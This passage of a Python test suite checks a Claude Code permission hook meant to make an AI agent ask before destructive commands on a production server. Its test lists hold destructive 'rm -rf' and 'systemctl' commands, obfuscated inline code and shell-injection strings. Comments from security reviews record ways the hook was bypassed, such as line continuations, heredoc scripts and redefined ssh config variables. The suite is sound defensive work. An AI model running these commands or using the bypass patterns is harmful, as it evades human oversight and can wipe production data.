    hooks = json.loads((ROOT / ".claude" / "settings.json").read_text())["hooks"]["PreToolUse"]
    assert all(m["matcher"] == "Bash" for m in hooks if any("mainnet_guard" in h["command"] for h in m["hooks"]))
    ev = {"tool_name": "Write", "tool_input": {"file_path": str(ROOT / "tests" / "test_x.py"),
                                               "content": "CASES = [\"ssh mnew 'rm -rf /var/lib/openinterests-mainnet'\"]"}}
    assert mainnet_guard.pre(io.StringIO(json.dumps(ev))) == 0
    assert capsys.readouterr().out == ""


def test_replace_reads_its_proof_before_it_builds_anything():
    """The swap's own verb passes without a click: it reads the commit's proof before the candidate's code runs."""
    text = (ROOT / "deploy" / "mainnet-env.sh").read_text(encoding="utf-8")
    block = text.split("\n  replace)\n", 1)[1].split("\n    ;;\n", 1)[0]
    assert block.index('proof_holds "$NEW"') < block.index("build_release")


def test_a_commit_off_main_asks_when_github_is_unreadable(monkeypatch, capsys):
    """Fails closed (security review of 795f4a78): GitHub unreachable, the commit of the swap cannot be checked."""
    def boom(sha):
        raise RuntimeError("GitHub's main not readable")
    monkeypatch.setattr(mainnet_guard, "on_main", boom)
    ev = {"tool_input": {"command": f"{KIT} 'bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'"}}
    mainnet_guard.pre(io.StringIO(json.dumps(ev)))
    assert json.loads(capsys.readouterr().out)["hookSpecificOutput"]["permissionDecision"] == "ask"


#: `inspect` (dossier 79, lot 2 B): the installer's read for a diagnosis passes without a click — this exact gesture
INSPECT = "bash /root/openinterests/deploy/mainnet-env.sh inspect"


def test_the_installer_s_inspect_passes_without_a_click_as_check_does():
    assert _reason(f'{KIT} "{INSPECT}"') is None
    assert _reason(f"{KIT} '{INSPECT}'") is None


@pytest.mark.parametrize("remote", [
    f"{INSPECT} > /root/inspect.txt",                                                   # a redirection that writes
    f"{INSPECT} > /srv/openinterests-mainnet/current/x",
    f"{INSPECT}; rm -rf /var/lib/openinterests-mainnet/journal",                       # a chain to a destructive gesture
    f"{INSPECT} && systemctl stop openinterests-mainnet-approval.service",
    f"{INSPECT} | tee /root/inspect.txt",
    f"{INSPECT} || bash /root/openinterests/deploy/mainnet-env.sh rollback",
])
def test_inspect_chained_to_a_destructive_gesture_still_asks(remote):
    """Only the destructive asks (Vincent, 2026-11-30); a gesture chained to `inspect` is judged as itself."""
    assert _reason(f'{KIT} "{remote}"'), remote


def test_the_hook_answers_ask_in_claude_code_s_format(capsys):
    ev = {"tool_name": "Bash", "tool_input": {"command": "ssh vps-mainnet 'systemctl stop x'"}}
    assert mainnet_guard.pre(io.StringIO(json.dumps(ev))) == 0
    out = json.loads(capsys.readouterr().out)["hookSpecificOutput"]
    assert out["hookEventName"] == "PreToolUse" and out["permissionDecision"] == "ask"


def test_a_read_prints_nothing(capsys):
    ev = {"tool_name": "Bash", "tool_input": {"command": "ssh vps-mainnet 'uptime'"}}
    assert mainnet_guard.pre(io.StringIO(json.dumps(ev))) == 0
    assert capsys.readouterr().out == ""


def test_a_broken_event_never_blocks(capsys):
    assert mainnet_guard.pre(io.StringIO("not json")) == 0
    assert capsys.readouterr().out == ""


def test_a_merge_asks_nothing_and_nothing_is_recorded(capsys):
    """Vincent, 2026-11-30: « arrete completement de me demander de valider des commandes » — a merge destroys nothing:
    the merge script judges the head it was given, the auto mode rules let a ratified one run only on his words."""
    call = f'scripts/merge_when_green.sh 1568 --ratified "ok" --ratified-head {HEAD}'
    ev = {"tool_input": {"command": call}}
    assert mainnet_guard.pre(io.StringIO(json.dumps(ev))) == 0
    assert mainnet_guard.post(io.StringIO(json.dumps(ev))) == 0
    assert capsys.readouterr().out == ""


def test_the_hooks_are_registered():
    hooks = json.loads((ROOT / ".claude" / "settings.json").read_text())["hooks"]
    pre = [h["command"] for m in hooks["PreToolUse"] if m["matcher"] == "Bash" for h in m["hooks"]]
    post = [h["command"] for m in hooks["PostToolUse"] if m["matcher"] == "Bash" for h in m["hooks"]]
    assert any("mainnet_guard.py\" pre" in c for c in pre) and any("mainnet_guard.py\" post" in c for c in post)


#: THE SECURITY REVIEW READ ON 2026-12-01 (main since #1605): the guard was open by default — inline code given to an
#: interpreter, or an unknown program, passed when no destructive word was recognised in it. Vincent's « ok » on the
#: recommendation: no click for a gesture that destroys nothing, but these ask by default.
CLOSED_BY_DEFAULT = [
    # 1. inline code given to an interpreter on the machine that the guard does not read: python beyond reading and
    #    printing (an import, a call or an attribute outside a closed list), any other interpreter, awk that acts
    "ssh vps-mainnet \"python3 -c 'getattr(__import__(\\\"o\\\"+\\\"s\\\"), \\\"rem\\\"+\\\"ove\\\")(\\\"/srv/x\\\")'\"",
    "ssh vps-mainnet \"python3 -I -c 'import shutil'\"",
    "ssh vps-mainnet \"/usr/bin/python3 -c 'import shutil'\"",
    "ssh vps-mainnet \"/srv/openinterests-mainnet/current/.venv/bin/python -c 'import shutil'\"",
    "ssh vps-mainnet \"python3 -c 'open(\\\"/srv/x\\\", \\\"w\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'open(\\\"/srv/x\\\", m)'\"",
    "ssh vps-mainnet \"python3 -c 'from pathlib import Path; Path(\\\"/srv/x\\\").write_text(\\\"\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'from pathlib import Path; Path(\\\"/srv/a\\\").replace(\\\"/srv/b\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'import os; os.rename(\\\"/srv/a\\\", \\\"/srv/b\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'import os as o; o.listdir(1)'\"",
    "ssh vps-mainnet \"python3 -c 'import os; print(os.environ)'\"",
    "ssh vps-mainnet \"python3 -c 'import sys; sys.modules[1]'\"",
    "ssh vps-mainnet \"python3 -c 'print(().__class__)'\"",
    "ssh vps-mainnet \"python3 -c 'import urllib.request'\"",
    "ssh vps-mainnet \"python3 -c 'import json; json.dump(1, open(\\\"/srv/x\\\", \\\"w\\\"))'\"",
    "ssh vps-mainnet \"python3 -c 'f = open(\\\"/srv/x\\\"); f.write(1)'\"",
    "ssh vps-mainnet 'python3 - <<EOF\nimport shutil\nEOF'",
    "ssh vps-mainnet 'python3 - <<EOF\nprint(\"$(id)\")\nEOF'",
    f"{KIT} 'python3' <<'EOF'\nprint(1)\nEOF",
    "ssh vps-mainnet \"perl -e 'print 1'\"",
    "ssh vps-mainnet \"perl -ne 'print' /srv/x\"",
    "ssh vps-mainnet \"node -e 'console.log(1)'\"",
    "ssh vps-mainnet \"node --eval 'console.log(1)'\"",
    "ssh vps-mainnet \"ruby -e 'puts 1'\"",
    "ssh vps-mainnet \"php -r 'echo 1;'\"",
    "ssh vps-mainnet \"journalctl -u x | awk 'BEGIN{getline; print}'\"",
    "ssh vps-mainnet \"awk '{print > \\\"/srv/x\\\"}' /srv/y\"",
    "ssh vps-mainnet \"awk 'BEGIN{system(\\\"id\\\")}'\"",
    "ssh vps-mainnet \"gawk -i inplace '{print}' /srv/x\"",
    "ssh vps-mainnet \"lua -e 'print(1)'\"",
    "ssh vps-mainnet 'git -c core.pager=sh log'",
    "ssh vps-mainnet 'git -c core.fsmonitor=/root/x status'",
    "ssh vps-mainnet 'git -C /srv/x grep -O/root/x foo'",
    # 2. an unknown program that names a folder of Mainnet
    "ssh vps-mainnet 'openinterests-repair /var/lib/openinterests-mainnet/journal.jsonl'",
    "ssh vps-mainnet 'mytool --db=/var/lib/openinterests-mainnet/x.db'",
    "ssh vps-mainnet 'mytool /srv/openinterests-mainnet/current'",
    f"ssh vps-mainnet 'mytool {ETC}/go.json'",
    "ssh vps-mainnet 'cd /var/lib/openinterests-mainnet && mytool journal.jsonl'",
    "ssh vps-mainnet 'mytool /tmp/../srv/x'",
    "ssh vps-mainnet 'mytool /var/lib/openinterests-mainnet/*'",
    "ssh vps-mainnet 'mytool /var/*'",
    "ssh vps-mainnet 'mytool $DIR/x'",
    "ssh vps-mainnet 'ls /srv | xargs mytool'",
    "ssh vps-mainnet '/usr/local/bin/mytool /srv/x'",
    f"ssh vps-mainnet 'mytool {CLONE}/deploy/mainnet-swap.sh'",
    f"ssh vps-mainnet 'python3 -m json.tool {ETC}/trading.env'",
    # 3. git that writes a file through its own option
    "ssh vps-mainnet 'git -C /root/openinterests diff --output=/root/x.patch'",
    "ssh vps-mainnet 'git -C /root/openinterests diff --output /root/openinterests/src/x.py'",
    "ssh vps-mainnet 'git -C /srv/x log -p --output=/srv/y'",
    "ssh vps-mainnet 'git -C /srv/x format-patch -o /srv/y HEAD~1'",
]


@pytest.mark.parametrize("command", CLOSED_BY_DEFAULT)
def test_inline_code_an_unknown_program_on_mainnet_s_folders_or_a_git_output_asks(command):
    assert _reason(command), command


#: WHAT STAYS WITHOUT A CLICK: the reads, the installer's check and inspect, the decided swap, a local parser of a read
STAYS = [
    f"{KIT} 'readlink -f /srv/openinterests-mainnet/current'",
    f"{KIT} 'cat {ETC}/go.json; ls -la {ETC}/proofs; tail -20 /var/lib/openinterests-mainnet/x.log'",
    f"{KIT} 'grep -c x /srv/openinterests-mainnet/current/src/oi.css; du -sh /var/lib/openinterests-mainnet'",
    f"{KIT} 'journalctl -u openinterests-mainnet-web --since -1h | tail -20'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh check'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh inspect'",
    f"{KIT} '{SWAP} bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'cd {CLONE} && PYTHONPATH=src python3 scripts/machine/incidents.py check'",
    f"ssh vps-mainnet 'python3 -m json.tool {ETC}/go.json'",
    "ssh vps-mainnet 'openinterests-status --json'",
    "ssh vps-mainnet 'cd /root && openinterests-status --json'",
    "ssh vps-mainnet 'mytool /tmp/x'",
    "ssh vps-mainnet 'awk \"{print}\" /srv/x'",
    "ssh vps-mainnet \"awk -F: '{print \\$1}' /var/lib/openinterests-mainnet/x.log\"",
    "ssh vps-mainnet \"busybox awk '{print}' /srv/x\"",
    f"{KIT} 'systemctl list-units \"openinterests*\" --no-legend | awk \"{{print \\$1,\\$3}}\"'",
    f"ssh vps-mainnet 'git -C {CLONE} diff --stat HEAD~1; git -C {CLONE} diff --output=/tmp/x.patch'",
    f"{KIT} 'cat {ETC}/go.json' | python3 -c 'import json,sys; print(json.load(sys.stdin)[\"scope\"])'",
    f"{KIT} 'journalctl -u openinterests-mainnet-web -n 50' | awk '{{print $1}}'",
    # inline python that only reads and prints — the guard reads it (Vincent: « je ne veux pas gérer ces commandes »)
    "ssh vps-mainnet \"python3 -c 'import json; print(json.load(open(\\\"/srv/x\\\")))'\"",
    f"{KIT} 'cd {ETC} && python3 -c \"import json;print(json.load(open(\\\"go.json\\\")))\"'",
    f"{KIT} \"tail -n 400 /var/log/caddy/x.log | python3 -c '\nimport sys,json,datetime\nfor l in sys.stdin:\n"
    f"    r=json.loads(l)\n    print(r.get(\\\"status\\\"), r[\\\"request\\\"][\\\"uri\\\"].replace(\\\"a\\\", \\\"b\\\"))\n'\"",
    "ssh vps-mainnet 'python3 - <<EOF\nimport json, re\nh = open(\"/var/lib/openinterests-mainnet/x.html\").read()\n"
    "print(len(re.findall(\"x\", h)))\nsys.stdout.write(\"ok\")\nEOF'",
    f"{KIT} 'E=/var/lib/openinterests-mainnet; python3 - <<PY\nimport json\nb = json.load(open(\"$E/x.json\"))\n"
    f"print(sorted(b))\nPY'",
]


@pytest.mark.parametrize("command", STAYS)
def test_the_gestures_without_a_click_stay_without_one(command):
    assert _reason(command) is None, _reason(command)


@pytest.mark.parametrize("command", [
    "python3 -c 'print(\"vps-mainnet\")'",
    "python3 -c 'import socket; socket.create_connection((\"104.223.114.59\", 22))'",
    "awk 'BEGIN{print \"mnew\"}'",
    "perl -e 'print qq(~/.cache/openinterests/mainnet-gestes/acces/id_ed25519_mnew)'",
])
def test_local_inline_code_that_names_the_machine_or_its_kit_asks(command):
    assert _reason(command), command


def test_the_installed_auto_mode_rules_are_not_read_a_limit_kept():
    """Not brought back (Vincent, 2026-12-01: « je ne veux pas être un goulot d'étranglement »): asking every Mainnet
    command while the installed rules differ from main's is the rain of clicks he refuses; the session start hook says
    the difference (`scripts/auto_mode.py check`), the guard does not ask on it."""
    assert not hasattr(mainnet_guard, "rules_installed")
    assert _reason(f"{KIT} 'readlink -f /srv/openinterests-mainnet/current'") is None


#: THE SECURITY REVIEW OF THIS BRANCH'S FIRST HEAD — three readings the guard did differently from the shell
REVIEW_OF_THE_BRANCH = [
    # 1. an option of an interpreter read wrongly stopped the reading: -W, -X take a value; a code option is read by
    #    its last letter, per interpreter; an option it does not know, in a command that names the machine, asks
    "python3 -W ignore -c 'import subprocess; subprocess.run([\"true\"])' mnew",
    "python3 -X dev -c 'print(\"vps-mainnet\")'",
    "node -r ./x.js -e 'require(\"child_process\").execSync(\"ssh mnew id\")'",
    "python3 -cprint\\(\\\"mnew\\\"\\)",
    "perl -Mstrict -e 'print 1' mnew",
    "ssh vps-mainnet \"python3 -W ignore -c 'import shutil'\"",
    "ssh vps-mainnet \"python3 -X dev -c 'import shutil'\"",
    # 2. a path glued to an option
    "ssh vps-mainnet 'mytool -o/srv/x'",
    "ssh vps-mainnet 'mytool -o/var/lib/openinterests-mainnet/journal.jsonl'",
    "ssh vps-mainnet 'mytool -O/etc/openinterests-mainnet/go.json'",
    # 3. an interpreter behind uv run, pipx run, poetry run; an unknown program given code
    "ssh vps-mainnet \"uv run python -c 'import shutil'\"",
    "ssh vps-mainnet \"uv run --with requests python3 -c 'import shutil'\"",
    "ssh vps-mainnet \"poetry run python -c 'import shutil'\"",
    "ssh vps-mainnet 'pipx run cowsay x'",
    "ssh vps-mainnet 'uvx cowsay x'",
    "uv run python -c 'import os; print(\"mnew\")'",
    "ssh vps-mainnet \"mytool -c 'print(1)'\"",
    "ssh vps-mainnet \"mytool -e 'print(1)'\"",
    "ssh vps-mainnet \"mytool --eval 'print(1)'\"",
    "ssh vps-mainnet \"mytool --eval='print(1)'\"",
]


@pytest.mark.parametrize("command", REVIEW_OF_THE_BRANCH)
def test_the_review_of_the_branch_s_first_head_asks(command):
    assert _reason(command), command


#: OUR REAL MAINNET GESTURES — copied from the transcripts of the last deployments (2026-11-30 and 2026-12-01): the
#: deposit of a proof and a bundle, the clone's fast-forward, the swap, its log, check, inspect, the incidents check,
#: journalctl, systemctl, reads. None asks.
DEPLOYED = ("81e976f50ceb06ad303fefd1d7af96c7ad9c65de", "ff84a4a1d7e66170f9eb8d311bcbcb358e11df85",
            "7410311f7cfd2c10c84658612c525b830701351e")
C = "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config"
REAL = [
    f"{C}\nscp -q -F $C /Users/vsalamand/.cache/openinterests/proofs/{DEPLOYED[0]}.json "
    f"mnew:/etc/openinterests-mainnet/proofs/{DEPLOYED[0]}.json && scp -q -F $C "
    f"/Users/vsalamand/.cache/openinterests/oi-{DEPLOYED[0]}.bundle mnew:/root/",
    f"{C}\nssh -F $C mnew \"git -C /root/openinterests fetch -q /root/oi-{DEPLOYED[0]}.bundle "
    f"refs/heads/oi-deliver:refs/deploy/oi-deliver && git -C /root/openinterests merge --ff-only -q {DEPLOYED[0]} && "
    f"git -C /root/openinterests rev-parse --short=8 HEAD\"",
    f"{C}\nssh -F $C mnew \"systemd-run --unit=oi-swap-20261130T142032 "
    f"--property=StandardOutput=file:/root/oi-swap-20261130T142032.log "
    f"--property=StandardError=file:/root/oi-swap-20261130T142032.log bash /root/openinterests/deploy/mainnet-swap.sh "
    f"{DEPLOYED[0]}\"",
    f"{C}; ssh -F $C mnew \"sed -n '/every precondition read/,\\$p' /root/oi-swap-20261130T142032.log\"",
    f"{C}; ssh -F $C mnew \"cd /srv/openinterests-mainnet/releases/{DEPLOYED[0]} 2>/dev/null || cd /root/openinterests; "
    f"sudo -u oi-mainnet env OI_STATE_DIR=/var/lib/openinterests-mainnet python3 scripts/machine/incidents.py check 2>&1 "
    f"| tail -n 15\"",
    f"{C}; ssh -F $C mnew \"journalctl -u openinterests-mainnet-dashboard.service --since '14:25' --no-pager -o short-iso "
    f"| grep -viE ' 200 | 304 ' | tail -n 60\"",
    f"{C}; ssh -F $C mnew \"cmp /etc/systemd/system/openinterests-mainnet.slice "
    f"/srv/openinterests-mainnet/current/.mainnet-units/openinterests-mainnet.slice && echo slice identical\"",
    f"{C}; ssh -F $C mnew 'date -u +%T; for u in markets-facts strategies-scan momentum-capture; do echo \"$u: "
    f"$(systemctl is-active openinterests-mainnet-$u.service)\"; done; journalctl -u "
    f"openinterests-mainnet-markets-facts.service --since \"-26h\" -o short-iso --no-pager | grep -E "
    f"\"Started|Finished|Deactivated|Consumed\" | tail -n 8'",
    f"{C}; ssh -F $C mnew \"grep -c lb_try /etc/caddy/oi/mainnet.caddy; grep -n 'reverse_proxy' /etc/caddy/oi/mainnet.caddy\"",
    f"git branch -f oi-deliver {DEPLOYED[1]} && git bundle create -q /Users/vsalamand/.cache/openinterests/oi-{DEPLOYED[1]}"
    f".bundle {DEPLOYED[0]}..oi-deliver && {C} && scp -q -F $C /Users/vsalamand/.cache/openinterests/oi-{DEPLOYED[1]}"
    f".bundle mnew:/root/ && echo copied",
    f"{C}; date -u +%T; ssh -F $C mnew \"grep -E '^[0-9:]{{8}} |^DONE|^STOP|ERROR|REFUSED' "
    f"/root/oi-swap-20261130T190043.log | tail -n 20\"",
    f"{C}; ssh -F $C mnew \"cd /srv/openinterests-mainnet/current && sudo -u oi-mainnet env "
    f"OI_STATE_DIR=/var/lib/openinterests-mainnet python3 scripts/machine/incidents.py check 2>&1 | tail -n 5; readlink "
    f"/srv/openinterests-mainnet/current; grep -c lb_try /etc/caddy/oi/mainnet.caddy\"",
    "ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config mnew \"bash /root/openinterests/deploy/mainnet-env.sh "
    "inspect\"",
    "ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config mnew \"bash /root/openinterests/deploy/mainnet-env.sh "
    "check\"",
    "ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config mnew \"journalctl -u "
    "openinterests-mainnet-momentum-capture.service --since 2026-11-30 -p warning --no-pager -o short-iso -n 30\"",
    "ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config -o BatchMode=yes -o ConnectTimeout=10 mnew 'hostname; "
    "date -u +%FT%TZ; git -C /root/openinterests log -1 --format=\"%h %ci\"; systemctl list-units --type=service "
    "--type=timer --all --no-pager --no-legend | grep -i -E \"openinterests\" | grep -v \"alert@\"; ls /var/lib/ | grep "
    "-i openinterests' 2>&1 | sed -E 's/[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+/<ip>/g'",
    f"{C}; for i in $(seq 1 40); do out=$(ssh -F $C mnew \"tail -5 /root/oi-swap-20261201T094551.log\"); echo \"$out\" | "
    f"grep -qE \"DONE|STOP\" && break; sleep 15; done; ssh -F $C mnew \"cat /root/oi-swap-20261201T094551.log\" | tail -30",
    f"{C}; ssh -F $C mnew \"bash /root/openinterests/deploy/mainnet-env.sh inspect\" 2>&1 | tail -15",
    f"{C}; ssh -F $C mnew \"systemctl status openinterests-mainnet-web --no-pager; systemctl is-active "
    f"openinterests-mainnet-approval\"",
    # reads that asked on main: a variable for the kit, inline python or awk that only reads, /tmp scratch, a sed script
    "ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config mnew \"OI_ALERT_STATE=/var/lib/openinterests-mainnet-"
    "alerts /srv/openinterests-mainnet/current/.venv/bin/python -I -B /srv/openinterests-mainnet/current/scripts/machine/"
    "incidents.py check\"",
    f"{C}; ssh -F $C mnew \"tail -n 400 /var/log/caddy/openinterests.log | python3 -c '\nimport sys,json,datetime\nfor l "
    f"in sys.stdin:\n    try: r=json.loads(l)\n    except Exception: continue\n    q=r.get(\\\"request\\\",{{}}); "
    f"u=q.get(\\\"uri\\\",\\\"\\\")\n    if \\\"pump\\\" in u.lower() or \\\"/api/\\\" in u:\n        "
    f"t=datetime.datetime.utcfromtimestamp(r[\\\"ts\\\"]).strftime(\\\"%H:%M:%S\\\")\n        print(t, r.get(\\\"status\\\"), "
    f"q.get(\\\"method\\\"), u[:110], round(r.get(\\\"duration\\\",0),2))\n' | tail -n 60\"",
    f"{C}; ssh -F $C mnew \"ls /etc/systemd/system | grep '^openinterests-mainnet-' | sort > /tmp/oi-installed.txt; ls "
    f"/srv/openinterests-mainnet/current/.mainnet-units | sort > /tmp/oi-release.txt; comm -23 /tmp/oi-installed.txt "
    f"/tmp/oi-release.txt; for f in \\$(cat /tmp/oi-release.txt); do cmp -s /etc/systemd/system/\\$f "
    f"/srv/openinterests-mainnet/current/.mainnet-units/\\$f || echo differs: \\$f; done; rm -f /tmp/oi-installed.txt "
    f"/tmp/oi-release.txt\"",
    f"{C}; ssh -F $C mnew 'for u in paper momentum-capture; do s=openinterests-mainnet-$u.service; n=$(journalctl -u $s "
    f"--since \"-2h\" -o short-unix --no-pager | grep -cE \"Started|Finished\"); d=$(systemctl show $s -p "
    f"ExecMainStartTimestampMonotonic -p ExecMainExitTimestampMonotonic --value | paste -sd\" \" - | awk \"{{if (\\$2>\\$1) "
    f"printf \\\"%.1f\\\", (\\$2-\\$1)/1e6; else print \\\"running\\\"}}\"); echo \"$u: last run ${{d}}s; events: $n\"; done'",
    "ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config -o BatchMode=yes mnew 'f=$(ls -t $(find "
    "/var/lib/openinterests-mainnet -maxdepth 3 -iname \"*facts*.json\" 2>/dev/null) 2>/dev/null | head -1); echo F=$f; "
    "python3 - \"$f\" <<EOF\nimport json,sys\nd=json.load(open(sys.argv[1])); m=d.get(\"markets\",{})\nliq=[k for k,v in "
    "m.items() if float((v.get(\"volume_usd\") or {}).get(\"24h\") or 0)>=5e6]\nprint(\"markets\",len(m),len(liq))\nEOF' "
    "2>&1 | sed -E 's/[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+/<ip>/g'",
    "ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config -o BatchMode=yes mnew 'set +e; "
    "R=/var/lib/openinterests-mainnet; du -sh $R/spot/* 2>&1; python3 - <<EOF\nimport json,gzip,glob,datetime as d\n"
    "R=\"/var/lib/openinterests-mainnet/spot/coinbase\"\nfor f in glob.glob(R+\"/1h/*.jsonl.gz\"):\n    o=[json.loads(l)"
    ".get(\"open_ms\") for l in gzip.open(f,\"rt\") if l.strip()]\nEOF\nfor u in \"https://api.binance.com/api/v3/ping\"; "
    "do curl -s -o /dev/null -m 15 -w \"%{http_code} $u\\n\" \"$u\"; done' 2>&1 | sed -E 's/[0-9]+\\.[0-9]+/<ip>/g'",
    f"F=$HOME/.cache/openinterests/mainnet-gestes/acces/ssh_config; ssh -F $F mnew 'cd /root/openinterests && bash "
    f"deploy/mainnet-env.sh check 2>&1 | tail -15; readlink /srv/openinterests-mainnet/current'",
]


@pytest.mark.parametrize("command", REAL)
def test_none_of_our_real_mainnet_gestures_asks(monkeypatch, command):
    monkeypatch.setattr(mainnet_guard, "on_main", lambda sha: sha in DEPLOYED)
    assert _reason(command) is None, _reason(command)


#: OUR REAL DESTRUCTIVE GESTURES OF THE SAME WEEK — each still asks
REAL_DESTRUCTIVE = [
    "ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config -o BatchMode=yes mnew 'cd /srv/openinterests-mainnet/"
    "current && journalctl -u openinterests-mainnet-approval --since \"2026-11-30 06:17\" --no-pager | grep -c x; "
    "rm -f /root/oi-mainnet-bde40cda.bundle'",
    "ssh -o BatchMode=yes root@104.223.114.59 'systemctl start --no-block openinterests-mainnet-markets-facts.service'",
    "ssh -o BatchMode=yes root@104.223.114.59 'systemctl reboot'",
    "OLD=root@64.31.63.249; NEW=root@104.223.114.59\nssh -o BatchMode=yes $NEW 'set -e; rm -rf /root/rehearsal-copy'",
]


@pytest.mark.parametrize("command", REAL_DESTRUCTIVE)
def test_our_real_destructive_gestures_still_ask(command):
    assert _reason(command), command


#: THE NON-REGRESSION OF 2026-12-01 (Vincent: « il faut que ce soit persistent et ancré ») — a text that cites
#: destructive Mainnet commands without running them never asks; the same commands run do
CITED_THEN_RUN = [
    ("python3 - <<'PYEOF'\nfrom pathlib import Path\nPath('tests/test_x.py').write_text(\"X = ['ssh mnew rm -rf "
     "/var/lib/openinterests-mainnet']\")\nPYEOF",
     "ssh mnew 'rm -rf /var/lib/openinterests-mainnet'"),
    ("cat > /tmp/body.md <<'EOF'\n**Result.** `ssh vps-mainnet 'systemctl stop openinterests-mainnet-web'` asks.\nEOF\n"
     "gh pr edit 1 --body-file /tmp/body.md",
     "ssh vps-mainnet 'systemctl stop openinterests-mainnet-web'"),
    ("git commit -qm \"The guard asks for ssh mnew 'rm -rf /srv/x'\"",
     "ssh mnew 'rm -rf /srv/x'"),
    ("git commit -q -F - <<'EOF'\nscp go.json mnew:/etc/openinterests-mainnet/go.json asks\nEOF",
     "scp go.json mnew:/etc/openinterests-mainnet/go.json"),
    ("python3 - <<'EOF'\nprint(\"ssh mnew 'rm -rf /srv/x'\")\nEOF",
     "python3 - <<'EOF'\nimport subprocess\nsubprocess.run([\"ssh\", \"mnew\", \"rm -rf /srv/x\"])\nEOF"),
]


#: THE AUTOMATIC SECURITY REVIEW OF THE BRANCH'S SECOND HEAD — five findings, each now asks
SECOND_REVIEW_ASKS = [
    # 1. a heredoc is data only when nothing else runs the file it wrote, nor a shell or an interpreter
    "cat > /tmp/x.sh <<'EOF'\nssh mnew 'rm -rf /var/lib/openinterests-mainnet'\nEOF\nbash /tmp/x.sh",
    "cat > /tmp/x.sh <<'EOF'\nssh mnew 'rm -rf /srv/x'\nEOF\nchmod +x /tmp/x.sh && /tmp/x.sh",
    "cat > /tmp/x.sh <<'EOF'\nssh mnew 'rm -rf /srv/x'\nEOF\nsource /tmp/x.sh",
    "cat > /tmp/x.sh <<'EOF'\nssh mnew 'rm -rf /srv/x'\nEOF\n. /tmp/x.sh",
    "cat > /tmp/x.py <<'EOF'\nimport subprocess\nsubprocess.run(['ssh', 'mnew', 'rm -rf /srv/x'])\nEOF\npython3 /tmp/x.py",
    "python3 - <<'EOF'\nimport os\ngetattr(os, 'sys' + 'tem')(\"ssh mnew 'rm -rf /srv/x'\")\nEOF",
    "python3 - <<'EOF'\n__import__('o' + 's').system(\"ssh mnew 'rm -rf /srv/x'\")\nEOF",
    "python3 - <<'EOF'\nimport importlib\nimportlib.import_module('subpro' + 'cess')\n# mnew\nEOF",
    # 2. rm under /tmp is scratch only without a quote, a substitution, a variable or a glob after it
    "ssh vps-mainnet \"x=\\$(true); rm -rf /tmp/a \\\"/var/lib/openinterests-mainnet\\\"\"",
    "ssh vps-mainnet \"x=\\$(true); rm -rf /tmp/a $D\"",
    "ssh vps-mainnet \"x=\\$(true); rm -rf /tmp/a /tmp/../srv/*\"",
    "ssh vps-mainnet \"x=\\$(true); rm -rf /tmp/a ~/x\"",
    # 3. inline python: only (module, attribute) pairs that read; a module or open used as a value asks
    "ssh vps-mainnet \"python3 -c 'import os; os.rename(1, 2)'\"",
    "ssh vps-mainnet \"python3 -c 'import os; os.walk(1)'\"",
    "ssh vps-mainnet \"python3 -c 'import os; m = os; print(m)'\"",
    "ssh vps-mainnet \"python3 -c 'o = open; o(\\\"/srv/x\\\", \\\"w\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'import gzip; g = gzip.open; g(\\\"/srv/x\\\", \\\"wb\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'import json; json.dump(1, sys.stdout)'\"",
    "ssh vps-mainnet \"python3 -c 'from os import remove'\"",
    "ssh vps-mainnet \"python3 -c 'import shutil'\"",
    # 4. a variable set any other way is opaque, never read back
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; C+=.evil; scp -F $C /tmp/x.bundle mnew:/root/",
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; for C in /tmp/evil; do scp -F $C /tmp/x mnew:/root/; done",
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; read C; scp -F $C /tmp/x.bundle mnew:/root/",
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; export C=/tmp/evil; scp -F $C /tmp/x.bundle mnew:/root/",
    "C=~/.cache/openinterests/mainnet-gestes/acces/ssh_config; true && then C=/tmp/e; scp -F $C /tmp/x.bundle mnew:/root/",
    # 5. uv run, poetry run: an option the guard does not read asks
    "ssh vps-mainnet \"uv run --script /tmp/x.py\"",
    "ssh vps-mainnet \"poetry run --directory /tmp python3 scripts/machine/incidents.py check\"",
]


#: THE ADVERSARIAL REVIEW, FIRST PASS — what the relaxations let through, each now asks
ADVERSARIAL_PASS_1 = [
    # 1. a line continuation hid the verb
    "cd ~/Claude/openinterests && \\\n  ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config mnew "
    "'sudo systemctl restart openinterests-mainnet-web'",
    "timeout 60 \\\nssh vps-mainnet 'rm -rf /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'cd /tmp && \\\npython3 /tmp/x.py'",
    "ssh vps-mainnet 'systemctl \\\nrestart openinterests-mainnet-web'",
    # 2. an ssh behind if, while, until, caffeinate or bash -lc in a text the guard cannot parse
    "if ssh -F $C mnew 'systemctl restart openinterests-mainnet-web'; then echo \"$(date -u +%T)\"; fi",
    "until ssh mnew 'systemctl restart openinterests-mainnet-web'; do sleep \"$(echo 5)\"; done",
    "while ! ssh mnew 'rm -rf /srv/x'; do sleep $(echo 5); done",
    "caffeinate -i ssh mnew \"rm -rf /var/lib/openinterests-mainnet/x $(true)\"",
    "bash -lc \"ssh mnew 'rm -rf /srv/x'\" $(true)",
    "caffeinate -i ssh vps-mainnet 'systemctl stop openinterests-mainnet-web'",
